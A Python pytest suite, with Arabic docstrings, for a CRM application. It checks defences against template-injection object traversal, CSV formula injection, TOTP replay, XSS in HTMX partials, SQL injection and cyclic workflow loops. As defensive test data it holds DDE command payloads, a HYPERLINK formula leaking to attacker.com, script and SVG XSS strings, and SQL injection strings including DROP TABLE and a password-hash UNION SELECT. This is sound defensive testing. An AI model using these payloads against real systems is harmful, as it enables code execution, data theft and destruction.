"""
اختبارات الأمان الهجومي ومقاومة الاختراق (Adversarial Security & Penetration Tests).
مستوحاة من معايير Cloudflare Security Audit و OWASP ASVS v4.0.3:
- حظر استغلال محركات القوالب والوصول لكائنات بايثون (SSTI & Object Traversal).
- تحصين تصدير واستيراد ملفات CSV ضد حقن الصيغ والمعادلات (CWE-1236 / CSV Formula Injection).
- منع هجمات إعادة استخدام رموز المصادقة الثنائية (RFC 6238 TOTP Replay Attacks).
- تعقيم نصوص HTMX الجزئية ضد ثغرات حقن السكربتات (Cross-Site Scripting / XSS).
- أمان استعلامات الفلترة والبحث ضد حقن الـ SQL.
- كبح الحلقات اللانهائية في محرك مسارات العمل (Infinite Graph Traversal Loop Guard).
"""

from decimal import Decimal

import pyotp
import pytest
from httpx import AsyncClient
from sqlalchemy.ext.asyncio import AsyncSession

from nexuscrm.core.config import settings
from nexuscrm.core.security import create_2fa_pre_auth_token, create_access_token
from nexuscrm.modules.auth.models import User, UserRole
from nexuscrm.modules.contacts.models import Contact, ContactStage
from nexuscrm.modules.pipeline.models import Deal
from nexuscrm.modules.tickets.models import TicketPriority, TicketStatus
from nexuscrm.modules.tickets.schemas import TicketCreate
from nexuscrm.modules.tickets.service import ticket_service
from nexuscrm.modules.workflows.engine import (
    get_nested_value,
    interpolate_context,
    workflow_engine,
)
from nexuscrm.modules.workflows.models import (
    WorkflowRunStatus,
    WorkflowTriggerType,
)
from nexuscrm.modules.workflows.repository import workflow_repository
from nexuscrm.modules.workflows.schemas import WorkflowCreate


@pytest.fixture
def auth_client(client: AsyncClient, test_user: User) -> AsyncClient:
    """تجهيز عميل مصادق يحمل HttpOnly Cookie لمستخدم مسجل."""
    token = create_access_token(subject=test_user.id)
    client.cookies.set(settings.COOKIE_NAME, token)
    return client


# ==============================================================================
# 1. SSTI & Object Traversal Attack Vectors (Cloudflare ATTACK-CLASSES)
# ==============================================================================


def test_ssti_workflow_context_blocks_dunder_class_mro():
    """
    التحقق من حظر الوصول لخصائص كائنات بايثون المحمية (Dunder Attributes)
    مثل __class__ و __mro__ و __subclasses__ لمنع استكشاف بنية النظام واختراق الذاكرة.
    """

    class MockContact:
        name = "أحمد محمد"
        secret_key = "CONFIDENTIAL_KEY"

    context = {"contact": MockContact()}

    # محاولة قراءة MRO للكائن عبر الـ Dunder
    malicious_template = "مرحباً {{contact.__class__.__mro__}}"
    result = interpolate_context(malicious_template, context)
    assert result == "مرحباً "

    # فحص دالة get_nested_value مباشرة للتأكد من رفض أي مفتاح يبدأ بـ _
    assert get_nested_value(context, "contact.__class__") is None
    assert get_nested_value(context, "contact.__class__.__mro__") is None
    assert get_nested_value(context, "contact._sa_instance_state") is None


def test_ssti_workflow_context_blocks_globals_access():
    """التحقق من حظر الوصول إلى بيئة بايثون العامة (__globals__) عبر الدوال أو الكائنات."""

    class DummyObj:
        def dummy_method(self):
            pass

    context = {"obj": DummyObj()}
    assert get_nested_value(context, "obj.dummy_method.__globals__") is None
    assert interpolate_context("{{obj.dummy_method.__globals__}}", context) == ""


def test_ssti_workflow_context_blocks_callables():
    """التحقق من حظر استدعاء أو تسريب الدوال (Callables / Lambdas) داخل سياق القوالب."""
    context = {
        "regular_text": "قيمة سليمة",
        "malicious_func": lambda: "EXPLOITED_DATA",
    }
    assert get_nested_value(context, "malicious_func") is None
    assert interpolate_context("النتيجة: {{malicious_func}}", context) == "النتيجة: "
    assert interpolate_context("النتيجة: {{regular_text}}", context) == "النتيجة: قيمة سليمة"


# ==============================================================================
# 2. CSV Formula Injection Attack Vectors (CWE-1236 / OWASP ASVS 5.1.5)
# ==============================================================================


async def test_csv_injection_deal_export_sanitization(
    auth_client: AsyncClient,
    db_session: AsyncSession,
    test_user: User,
):
    """
    التحقق من تحصين تصدير الصفقات إلى CSV:
    أي صفقة تبدأ بـ =, +, -, @ يجب استباقها بعلامة اقتباس (') لضمان عدم تنفيذها في Excel.
    """
    test_user.role = UserRole.ADMIN
    await db_session.flush()

    contact = Contact(name="عميل اختبار CSV صفقات", stage=ContactStage.LEAD, is_deleted=False)
    db_session.add(contact)
    await db_session.flush()

    deal_formula1 = Deal(
        title="=cmd|' /C calc'!A0",
        value=Decimal("50000"),
        currency="SAR",
        stage=ContactStage.LEAD,
        contact_id=contact.id,
        is_deleted=False,
    )
    deal_formula2 = Deal(
        title="@SUM(1+1)*cmd|' /C calc'!A0",
        value=Decimal("75000"),
        currency="SAR",
        stage=ContactStage.LEAD,
        contact_id=contact.id,
        is_deleted=False,
    )
    deal_formula3 = Deal(
        title="-2+3+cmd|' /C notepad'!A0",
        value=Decimal("10000"),
        currency="SAR",
        stage=ContactStage.LEAD,
        contact_id=contact.id,
        is_deleted=False,
    )
    db_session.add_all([deal_formula1, deal_formula2, deal_formula3])
    await db_session.flush()

    resp = await auth_client.get("/pipeline/export/csv")
    assert resp.status_code == 200
    assert "text/csv" in resp.headers["content-type"]

    csv_text = resp.text
    assert "'=cmd|' /C calc'!A0" in csv_text
    assert "'@SUM(1+1)*cmd|' /C calc'!A0" in csv_text
    assert "'-2+3+cmd|' /C notepad'!A0" in csv_text


async def test_csv_injection_contact_export_sanitization(
    auth_client: AsyncClient,
    db_session: AsyncSession,
    test_user: User,
):
    """التحقق من تحصين تصدير العملاء ضد حقن الصيغ في الاسم والشركة والملاحظات."""
    test_user.role = UserRole.ADMIN
    await db_session.flush()

    contact = Contact(
        name="=1+2';=cmd|...",
        company="@EvilCorp",
        notes="+966555555555-cmd|...",
        stage=ContactStage.LEAD,
        is_deleted=False,
    )
    db_session.add(contact)
    await db_session.flush()

    resp = await auth_client.get("/contacts/export")
    assert resp.status_code == 200

    csv_text = resp.text
    assert "'=1+2';=cmd|..." in csv_text
    assert "'@EvilCorp" in csv_text
    assert "'+966555555555-cmd|..." in csv_text


async def test_csv_injection_ticket_export_sanitization(
    auth_client: AsyncClient,
    db_session: AsyncSession,
    test_user: User,
):
    """التحقق من تحصين تصدير تذاكر الدعم الفني ضد حقن الصيغ في العنوان والوصف."""
    test_user.role = UserRole.ADMIN
    await db_session.flush()

    contact = Contact(name="عميل تذكرة CSV", stage=ContactStage.LEAD, is_deleted=False)
    db_session.add(contact)
    await db_session.commit()
    await db_session.refresh(contact)

    ticket = await ticket_service.create_ticket(
        db_session,
        TicketCreate(
            subject='=HYPERLINK("http://attacker.com/leak?data=", "انقر هنا لتحديث التذكرة")',
            description='@DDE("cmd";"/C calc";"__dummy__")',
            contact_id=contact.id,
            priority=TicketPriority.URGENT,
            status=TicketStatus.OPEN,
        ),
    )
    await db_session.commit()
    assert ticket.id is not None

    resp = await auth_client.get("/tickets/export")
    assert resp.status_code == 200

    csv_text = resp.text
    assert "'=HYPERLINK(" in csv_text
    assert "'@DDE(" in csv_text


# ==============================================================================
# 3. TOTP 2FA Replay Attack Vectors (RFC 6238 §5.2)
# ==============================================================================


async def test_totp_token_replay_rejected_at_login(
    client: AsyncClient,
    db_session: AsyncSession,
    test_user: User,
):
    """
    التحقق من حماية إعادة استخدام رمز الـ TOTP (Replay Attack Prevention):
    عند استخدام رمز التحقق لمرة واحدة، يجب حظره فوراً ورفض أي محاولة لاحقة
    بنفس الرمز خلال نافذة الـ 90 ثانية.
    """
    secret = pyotp.random_base32()
    test_user.totp_secret = secret
    test_user.is_2fa_enabled = True
    test_user.backup_codes = ["BACKUP01", "BACKUP02"]
    await db_session.commit()
    await db_session.refresh(test_user)

    totp = pyotp.TOTP(secret)
    valid_code = totp.now()

    pre_auth_token = create_2fa_pre_auth_token(subject=test_user.id)

    # 1. المحاولة الأولى باستخدام الرمز الصحيح: تنجح بإعادة التوجيه (303)
    resp1 = await client.post(
        "/auth/login/2fa",
        data={"pre_auth_token": pre_auth_token, "code": valid_code},
        follow_redirects=False,
    )
    assert resp1.status_code == 303
    assert settings.COOKIE_NAME in resp1.cookies

    # 2. محاولة هجوم Replay بنفس الرمز فوراً برمز pre_auth جديد: يجب أن ترفض قطعياً برمز 400!
    pre_auth_token_replay = create_2fa_pre_auth_token(subject=test_user.id)
    resp2 = await client.post(
        "/auth/login/2fa",
        data={"pre_auth_token": pre_auth_token_replay, "code": valid_code},
        follow_redirects=False,
    )
    assert resp2.status_code == 400


# ==============================================================================
# 4. HTMX XSS & Context Swapping Payloads (Cloudflare WEB-PROTOCOL-AND-AUTH)
# ==============================================================================


async def test_htmx_xss_contact_name_escaped_in_partial_swap(
    auth_client: AsyncClient,
    db_session: AsyncSession,
):
    """
    التحقق من تعقيم مدخلات العميل ضد هجمات الـ XSS عند استبدال عناصر HTMX الجزئية:
    التأكد من عدم تمرير وسوم HTML خام مثل <script> أو <img onerror=...> دون تعقيم.
    """
    xss_payload = 'XSS_TEST_<script>alert("XSS")</script>'
    resp = await auth_client.post(
        "/contacts",
        data={
            "name": xss_payload,
            "phone": "+966509998877",
            "email": "xss_victim@example.com",
            "stage": "lead",
            "source": "website",
        },
        headers={"HX-Request": "true"},
    )
    assert resp.status_code == 201

    # التأكد من أن الوسوم تظهر مشفرة كـ HTML Entities وليست كعناصر قابلة للتنفيذ في DOM
    assert "<script>" not in resp.text
    assert "&lt;script" in resp.text
    assert "&lt;/script&gt;" in resp.text


async def test_htmx_xss_ticket_subject_escaped_in_table(
    auth_client: AsyncClient,
    db_session: AsyncSession,
    test_user: User,
):
    """التحقق من تعقيم موضوع التذكرة ضد ثغرات XSS في جدول التذاكر وتحديثاته اللحظية."""
    contact = Contact(name="عميل فحص XSS التذاكر", stage=ContactStage.LEAD, is_deleted=False)
    db_session.add(contact)
    await db_session.commit()
    await db_session.refresh(contact)

    xss_subject = "TICKET_XSS_<svg onload=alert(1)>"
    ticket = await ticket_service.create_ticket(
        db_session,
        TicketCreate(
            subject=xss_subject,
            description="وصف تجريبي محمي",
            contact_id=contact.id,
            priority=TicketPriority.MEDIUM,
            status=TicketStatus.OPEN,
        ),
    )
    await db_session.commit()
    assert ticket.id is not None

    resp = await auth_client.get(
        f"/tickets?search={xss_subject[:10]}", headers={"HX-Request": "true"}
    )
    assert resp.status_code == 200

    # التأكد من التشفير الآمن للوسوم
    assert "<svg onload" not in resp.text
    assert "&lt;svg onload" in resp.text


# ==============================================================================
# 5. SQL Injection & Parameterized Query Resistance
# ==============================================================================


async def test_sql_injection_contact_filter_parameterized(
    auth_client: AsyncClient,
    db_session: AsyncSession,
):
    """
    التحقق من أن استعلامات البحث والفلترة معزولة تماماً بمعاملات مُعلمة (Parameterized)،
    وحقن الـ SQL الشائع لا يتسبب في أي انهيار (500) أو تسريب سجلات غير مصرح بها.
    """
    sqli_payloads = [
        "' OR '1'='1",
        "'; DROP TABLE contacts; --",
        "' UNION SELECT id, email, hashed_password FROM users --",
    ]

    for payload in sqli_payloads:
        resp = await auth_client.get(f"/contacts?query={payload}")
        assert resp.status_code == 200
        assert "Internal Server Error" not in resp.text


# ==============================================================================
# 6. Workflow Engine Infinite Loop & Max Steps Guard
# ==============================================================================


@pytest.mark.asyncio
async def test_workflow_engine_max_steps_guard_prevents_infinite_recursion(
    db_session: AsyncSession,
):
    """
    التحقق من قدرة محرك مسارات العمل على كبح الحلقات الدائرية (Cyclic Graphs):
    عند وجود دورة لا نهائية (Node A -> Node B -> Node A)،
    يجب أن يتدخل صمام الأمان MAX_STEPS_GUARD (50 خطوة) لإيقاف المسار ومنع انهيار الـ Worker.
    """
    contact = Contact(name="عميل اختبار الحلقة", stage=ContactStage.LEAD, is_deleted=False)
    db_session.add(contact)
    await db_session.flush()

    cyclic_graph = {
        "nodes": [
            {
                "id": "node_trigger",
                "type": "trigger",
                "config": {},
                "next": "node_loop_a",
            },
            {
                "id": "node_loop_a",
                "type": "action",
                "action_type": "update_stage",
                "config": {"action": "update_contact_stage", "stage": "lead"},
                "next": "node_loop_b",
            },
            {
                "id": "node_loop_b",
                "type": "action",
                "action_type": "update_stage",
                "config": {"action": "update_contact_stage", "stage": "qualified"},
                "next": "node_loop_a",  # ⚠️ حلقة لا نهائية تعود لـ node_loop_a
            },
        ]
    }

    wf = await workflow_repository.create_workflow(
        db_session,
        WorkflowCreate(
            name="مسار حلقي خبيث",
            trigger_type=WorkflowTriggerType.CONTACT_CREATED,
            workflow_graph=cyclic_graph,
            is_active=True,
        ),
    )

    run = await workflow_repository.create_run(
        db_session,
        workflow_id=wf.id,
        contact_id=contact.id,
        context_data={"test_mode": True},
    )

    executed_run = await workflow_engine.execute_run(db_session, run.id)

    # التحقق من أن سقف الأمان منع التعليق الدائم وسجل الفشل الآمن
    assert executed_run is not None
    assert executed_run.status == WorkflowRunStatus.FAILED
    assert "تجاوز الحد الأقصى المسموح للخطوات" in (executed_run.error_message or "")
